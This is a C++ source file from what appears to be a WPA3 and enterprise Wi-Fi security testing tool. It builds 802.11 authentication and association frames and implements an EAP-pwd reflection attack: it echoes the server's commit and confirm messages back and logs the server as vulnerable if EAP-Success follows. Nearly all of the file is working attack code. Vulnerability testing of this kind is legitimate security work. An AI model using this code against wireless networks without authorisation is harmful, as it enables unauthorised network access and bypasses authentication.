#include "attacks/enterprise/eap_helper.h"
#include <chrono>
#include <cstring>
#include <map>
#include <span>
#include "attacks/components/sniffer_helper.h"
#include "attacks/mc_mitm/MonitorSocket.h"
#include "attacks/sae_helper.h"
#include "logger/log.h"
#include "net_parser/byte_order.h"
#include "net_parser/dot11/dot11_defs.h"
#include "net_parser/llc_snap_defs.h"
#include "net_parser/radiotap_defs.h"

namespace wpa3_tester::eap_helper {
using namespace std;
using namespace chrono;
using namespace wpa3_tester::eap;

string extract_identity(span<const uint8_t> payload) {
	// RFC 3748 Sec.5.1: Type-Data starts after code+id+len+type
	constexpr size_t type_data_off = sizeof(EapHeader) + sizeof(EapType);
	if(payload.size() < type_data_off) { return "Empty"; }
	const uint16_t eap_len = byte_order::load_be<uint16_t>(payload, offsetof(EapHeader, length));
	if(eap_len <= type_data_off || eap_len > payload.size()) { return "Empty"; }
	return { reinterpret_cast<const char *>(payload.data() + type_data_off), (eap_len - type_data_off) };
}

EAP_Info parse_eap_frame(span<const uint8_t> payload) {
	// RFC 3748 Sec.4: Code(1) + ID(1) + Length(2) [+ Type(1) + Type-Data] for Req/Resp
	// RFC 3748 Sec.4.2-4.3: Success/Failure = Code + ID + Length only (4 bytes, no Type)
	EAP_Info info;
	if(payload.size() < sizeof(EapHeader)) { return info; }
	info.code = payload[offsetof(EapHeader, code)];
	if(info.code == CODE_SUCCESS || info.code == CODE_FAILURE) { return info; }
	if(payload.size() < sizeof(EapHeader) + sizeof(EapType)) { return info; }
	const auto type = static_cast<EapType>(payload[sizeof(EapHeader)]);
	info.type_code = static_cast<uint8_t>(type);
	if(type == TYPE_IDENTITY) {
		info.identity = extract_identity(payload);
	} else if(const auto it = eap_type_names.find(type); it != eap_type_names.end()) {
		info.method = string(it->second);
	} else {
		info.method = "Unknown-" + std::to_string(static_cast<uint8_t>(type));
	}
	// RFC 3748 Sec.5.7: Expanded = Type(1)+Vendor-Id(3)+Vendor-Type(4) = 8 bytes after EAP header
	if(type == TYPE_EXPANDED && payload.size() >= sizeof(EapHeader) + 8) {
		info.method = "Expanded-Method (Vendor: " + std::to_string(payload[sizeof(EapHeader) + 1]) + ")";
	}
	return info;
}

// EAP-pwd https://datatracker.ietf.org/doc/html/rfc5931
// EAPOL byte layout (after SNAP has been stripped):
//   [0]   EAPOL version
//   [1]   EAPOL type (0x00 = EAP packet)
//   [2-3] body length   (big-endian)
//  EAP-pwd header (3.1)
//   [4]   EAP code
//   (1=Request 2=Response 3=Success 4=Failure - defined by 4.1, 4.2. https://datatracker.ietf.org/doc/html/rfc3748)
//   [5]   EAP identifier - must change on each Request packet
//   [6-7] EAP length    (big-endian, includes code/id/length itself)
//   [8]   EAP type      (1=Identity  52=PWD)
//   [9]   PWD-Exch byte (L(Length included)|M|(more fragments)|opcode) - only when type=52
//   [10+] PWD data (if L bit set: [10-11]=total_length first)
//  Standard EAP-pwd
// +--------+                                     +--------+
// |        |                  EAP-pwd-ID/Request |        |
// |  EAP   |<------------------------------------|  EAP   |
// |  peer  |                                     | server |
// |        | EAP-pwd-ID/Response                 |        |
// |        |------------------------------------>|        |
// |        |                                     |        |
// |        |              EAP-pwd-Commit/Request |        |
// |        |<------------------------------------|        |
// |        |                                     |        |
// |        | EAP-pwd-Commit/Response             |        |
// |        |------------------------------------>|        |
// |        |                                     |        |
// |        |             EAP-pwd-Confirm/Request |        |
// |        |<------------------------------------|        |
// |        |                                     |        |
// |        | EAP-pwd-Confirm/Response            |        |
// |        |------------------------------------>|        |
// |        |                                     |        |
// |        |          EAP-Success                |        |
// |        |<------------------------------------|        |
// +--------+                                     +--------+
//	   Figure 2: A Successful EAP-pwd Exchange
optional<EapPwdFrame> parse_eap_pwd(const frame_raw_t &eapol) {
	constexpr size_t eap_code_off = offsetof(EapPwdPduHeader, eap) + offsetof(EapHeader, code);
	constexpr size_t eap_id_off = offsetof(EapPwdPduHeader, eap) + offsetof(EapHeader, identifier);
	constexpr size_t exch_off = offsetof(EapPwdPduHeader, exch);
	if(eapol.size() <= exch_off) { return nullopt; }
	if(eapol[offsetof(EapolHeader, type)] != EAPOL_EAP) { return nullopt; }
	if(eapol[eap_code_off] != CODE_REQUEST) { return nullopt; }
	if(eapol[offsetof(EapPwdPduHeader, type)] != TYPE_PWD) { return nullopt; }
	EapPwdFrame f;
	f.eap_id = eapol[eap_id_off];
	const uint8_t exch = eapol[exch_off];
	f.opcode = static_cast<PwdOpcode>(exch & PWD_OPCODE_MASK);
	const bool L_bit = exch >> PWD_L_BIT & 1;
	const size_t data_start = L_bit ? sizeof(EapPwdPduHeader) + sizeof(uint16_t) : sizeof(EapPwdPduHeader);
	if(eapol.size() < data_start) { return nullopt; }
	f.pwd_data.assign(eapol.begin() + static_cast<ptrdiff_t>(data_start), eapol.end());
	return f;
}

bool is_identity_request(const frame_raw_t &eapol, uint8_t &out_eap_id) {
	constexpr size_t type_off = offsetof(EapPwdPduHeader, type);
	constexpr size_t eap_code_off = offsetof(EapPwdPduHeader, eap) + offsetof(EapHeader, code);
	constexpr size_t eap_id_off = offsetof(EapPwdPduHeader, eap) + offsetof(EapHeader, identifier);
	if(eapol.size() < type_off + sizeof(EapType)) { return false; }
	if(eapol[offsetof(EapolHeader, type)] != EAPOL_EAP) { return false; }
	if(eapol[eap_code_off] != CODE_REQUEST) { return false; }
	if(eapol[type_off] != TYPE_IDENTITY) { return false; }
	out_eap_id = eapol[eap_id_off];
	return true;
}

bool is_eap_success(const frame_raw_t &eapol) {
	constexpr size_t eap_code_off = offsetof(EapPwdPduHeader, eap) + offsetof(EapHeader, code);
	if(eapol.size() < sizeof(EapolHeader) + sizeof(EapHeader)) { return false; }
	if(eapol[offsetof(EapolHeader, type)] != EAPOL_EAP) { return false; }
	return eapol[eap_code_off] == CODE_SUCCESS;
}

static frame_raw_t build_eapol_eap(const uint8_t eap_id, const vector<uint8_t> &eap_body) {
	// eap_body = everything after code/id/length (type byte onwards)
	const auto eap_len = static_cast<uint16_t>(sizeof(EapHeader) + eap_body.size());
	const EapolHeader eapol_hdr{ EAPOL_VERSION, EAPOL_EAP, byte_order::to_be(eap_len) };
	const EapHeader eap_hdr{ CODE_RESPONSE, eap_id, byte_order::to_be(eap_len) };
	frame_raw_t out(sizeof(EapolHeader) + sizeof(EapHeader));
	memcpy(out.data(), &eapol_hdr, sizeof(EapolHeader));
	memcpy(out.data() + sizeof(EapolHeader), &eap_hdr, sizeof(EapHeader));
	out.insert(out.end(), eap_body.begin(), eap_body.end());
	return out;
}

frame_raw_t build_identity_response(const uint8_t eap_id, const string_view identity) {
	vector<uint8_t> body;
	body.push_back(TYPE_IDENTITY);
	body.insert(body.end(), identity.begin(), identity.end());
	return build_eapol_eap(eap_id, body);
}

frame_raw_t build_pwd_id_response(const EapPwdFrame &request, const string_view peer_identity) {
	// PWD-ID data: Group(2) + RF(1) + PRF(1) + Token(4) + Prep(1) = 9 bytes fixed prefix
	vector<uint8_t> body;
	body.push_back(TYPE_PWD);
	body.push_back(PWD_OPCODE_ID); // PWD-Exch flags (opcode=1, no L/M)
	// echo fixed prefix
	const size_t copy_len = min(PWD_ID_PREFIX, request.pwd_data.size());
	body.insert(body.end(), request.pwd_data.begin(), request.pwd_data.begin() + static_cast<ptrdiff_t>(copy_len));
	// peer identity instead of server identity
	body.insert(body.end(), peer_identity.begin(), peer_identity.end());
	return build_eapol_eap(request.eap_id, body);
}

// shared helper for commit and confirm: both just flip code to Response, keep data.
static frame_raw_t reflect_pwd_frame(const EapPwdFrame &request, const uint8_t opcode) {
	vector<uint8_t> body;
	body.push_back(TYPE_PWD);
	body.push_back(opcode); // same opcode, no L/M bits
	body.insert(body.end(), request.pwd_data.begin(), request.pwd_data.end());
	return build_eapol_eap(request.eap_id, body);
}

frame_raw_t reflect_commit(const EapPwdFrame &request) {
	// group 19 (P-256): scalar(32) + element(64) = 96 bytes - just reflect verbatim
	return reflect_pwd_frame(request, PWD_OPCODE_COMMIT);
}

frame_raw_t reflect_confirm(const EapPwdFrame &request) {
	// group 19: confirm(32) - reflect verbatim
	return reflect_pwd_frame(request, PWD_OPCODE_CONFIRM);
}

bool send_eap_normal_EAP(EAP_Att &eap_att) {
	// EAP-Identity
	uint8_t eap_id = 0;
	const auto eapol = wait_eapol(eap_att, [&](const frame_raw_t &e) { return is_identity_request(e, eap_id); });
	if(!eapol) {
		log(LogLevel::WARNING, "No EAP-Identity request");
		return true;
	}
	log(LogLevel::INFO, "EAP-Identity Request id={}", static_cast<int>(eap_id));
	send_eapol(eap_att, build_identity_response(eap_id, eap_att.identity));
	return false;
}

bool send_eap_normal_EAP_pwd_ID(EAP_Att &eap_att) {
	// PWD-ID
	optional<EapPwdFrame> frame;
	if(!wait_eapol(eap_att, get_frame(frame, PWD_OPCODE_ID))) {
		log(LogLevel::WARNING, "EAP-pwd exchange ended without EAP-Success");
		return true;
	}
	log(LogLevel::INFO, "EAP-PWD-ID Request");
	send_eapol(eap_att, build_pwd_id_response(*frame, eap_att.identity));
	return false;
}

bool eap_pwd_wait_for_success(EAP_Att &eap_att) {
	// wait for EAP-Success after confirm
	const auto eapol = wait_eapol(eap_att, false);
	if(!eapol) {
		log(LogLevel::WARNING, "EAP exchange ended without EAP-Success");
		return false;
	}
	if(eapol->empty()) {
		log(LogLevel::INFO, "[!] EAP-Success received - server is vulnerable to reflection attack!");
		return true;
	}
	log(LogLevel::WARNING, "EAP ended without EAP-Success");
	return false;
}

bool do_auth(EAP_Att &eap_att) {
	const auto auth_frame = dot11::make_auth(eap_att.ap_mac,
		eap_att.att_mac,
		eap_att.ap_mac,
		dot11::AUTH_ALG_OPEN,
		dot11::AUTH_SEQ_REQ,
		dot11::STATUS_SUCCESS);
	const auto deadline = steady_clock::now() + eap_att.timeout;
	while(steady_clock::now() < deadline) {
		if(g_interrupted) { throw interrupted_err("do_auth loop"); }
		eap_att.sock.send(auth_frame, eap_att.channel);
		optional<bool> result;
		const auto start_time = steady_clock::now();
		const auto r = components::poll_sniffer<bool>(
			eap_att.sock.get_pcap_handle(), eap_att.timeout, [&](const frame_raw_t &p) -> optional<bool> {
				const auto f = sae_helper::parse_auth_frame(p);
				if(!f || f->addr1 != eap_att.att_mac || f->seq != dot11::AUTH_SEQ_RESP) { return nullopt; }
				log(LogLevel::DEBUG,
					"Auth response: algo={} seq={} status={}",
					static_cast<int>(f->algorithm),
					static_cast<int>(f->seq),
					static_cast<int>(f->status));
				if(f->status != dot11::STATUS_SUCCESS) {
					log(LogLevel::WARNING, "Auth rejected, status={}", static_cast<int>(f->status));
					result = false;
					return true;
				}
				log(LogLevel::INFO, "802.11 Authentication OK");
				result = true;
				return true;
			});
		eap_att.decrease_timeout(start_time);
		if(holds_alternative<StopReason>(r) && get<StopReason>(r) == StopReason::Interrupted) { return false; }
		if(result.has_value()) { return *result; }
	}
	log(LogLevel::WARNING, "Auth timeout");
	return false;
}

bool do_assoc(EAP_Att &eap_att) {
	static constexpr auto rsn_data = dot11::rsn_wpa2_8021x();
	const auto assoc_frame = dot11::make_assoc_req(eap_att.ap_mac, eap_att.att_mac, eap_att.ssid, rsn_data);
	pcap_t *handle = eap_att.sock.get_pcap_handle();
	const auto deadline = steady_clock::now() + eap_att.timeout;
	while(steady_clock::now() < deadline) {
		if(g_interrupted) { throw interrupted_err("do_assoc loop"); }
		eap_att.sock.send(assoc_frame, eap_att.channel);
		optional<bool> result;
		const auto start_time = steady_clock::now();
		const auto r =
			components::poll_sniffer<bool>(handle, eap_att.timeout, [&](const frame_raw_t &p) -> optional<bool> {
				const uint16_t rt_len = radiotap::get_rt_len(p);
				if(p.size() < rt_len + sizeof(dot11::MgmtHdr) + sizeof(dot11::AssocRespFixed)) { return nullopt; }
				const auto *hdr = reinterpret_cast<const dot11::MgmtHdr *>(p.data() + rt_len);
				if(hdr->subtype() != dot11::MGMT_ASSOC_RESP) { return nullopt; }
				if(hdr->addr1 != eap_att.att_mac) { return nullopt; }
				const uint16_t status_le = *reinterpret_cast<const uint16_t *>(
					p.data() + rt_len + sizeof(dot11::MgmtHdr) + offsetof(dot11::AssocRespFixed, status));
				if(status_le != dot11::STATUS_SUCCESS) {
					log(LogLevel::WARNING, "Assoc rejected, status={}", static_cast<int>(status_le));
					result = false;
					return true;
				}
				log(LogLevel::INFO, "802.11 Association OK");
				result = true;
				return true;
			});
		eap_att.decrease_timeout(start_time);
		if(holds_alternative<StopReason>(r) && get<StopReason>(r) == StopReason::Interrupted) { return false; }
		if(result.has_value()) { return *result; }
		// poll_sniffer timed out -> retransmit
	}
	log(LogLevel::WARNING, "Assoc timeout");
	return false;
}

void send_eapol(const EAP_Att &eap_att, const frame_raw_t &eapol) {
	const auto frame = dot11::make_data_eapol(eap_att.ap_mac, eap_att.att_mac, eapol);
	eap_att.sock.send(frame, eap_att.channel);
}

vector<uint8_t> extract_eapol(const frame_raw_t &p, const MacAddr &our_mac) {
	const uint16_t rt_len = radiotap::get_rt_len(p);
	if(!rt_len) { return {}; }
	if(components::radiotap_bad_fcs(p, rt_len)) { return {}; }
	if(p.size() <= rt_len + 1u) { return {}; }
	const auto *hdr = reinterpret_cast<const dot11::MgmtHdr *>(p.data() + rt_len);
	if(hdr->type() != dot11::TYPE_DATA) { return {}; }
	// addr1 = FC(2) + Duration(2) = offset 4 inside dot11 header
	if(p.size() < rt_len + offsetof(dot11::MgmtHdr, addr2)) { return {}; }
	const MacAddr addr1(p.data() + rt_len + 4);
	if(addr1 != our_mac && !addr1.is_broadcast()) { return {}; }
	const size_t dot11_hdr = hdr->subtype() >= dot11::QOS_DATA ? dot11::QOS_DATA_HDR_SIZE : sizeof(dot11::MgmtHdr);
	// LLC+SNAP: AA AA 03 | OUI(3) | EtherType(2) = 8 bytes total
	const size_t llc_off = rt_len + dot11_hdr;
	if(p.size() < llc_off + sizeof(llc_snap::Header)) { return {}; }
	const auto *llc = reinterpret_cast<const llc_snap::Header *>(p.data() + llc_off);
	if(llc->llc.dsap != llc_snap::LLC_DSAP_SNAP || llc->llc.ssap != llc_snap::LLC_SSAP_SNAP ||
		llc->llc.control != llc_snap::LLC_CTRL_UI) {
		return {};
	}
	if(byte_order::from_be<uint16_t>(llc->snap.ethertype) != ETHERTYPE_EAPOL) { return {}; }
	// EAPOL: version(1) + type(1) + length(2) + body; use length field to trim
	const size_t eapol_off = llc_off + sizeof(llc_snap::Header);
	if(p.size() < eapol_off + sizeof(EapolHeader)) { return {}; }
	constexpr size_t len_off = offsetof(EapolHeader, body_length);
	const uint16_t body_len = (static_cast<uint16_t>(p[eapol_off + len_off]) << 8) | p[eapol_off + len_off + 1];
	const size_t eapol_end = eapol_off + sizeof(EapolHeader) + body_len;
	if(eapol_end > p.size()) { return {}; }
	return { p.begin() + static_cast<ptrdiff_t>(eapol_off), p.begin() + static_cast<ptrdiff_t>(eapol_end) };
}
}
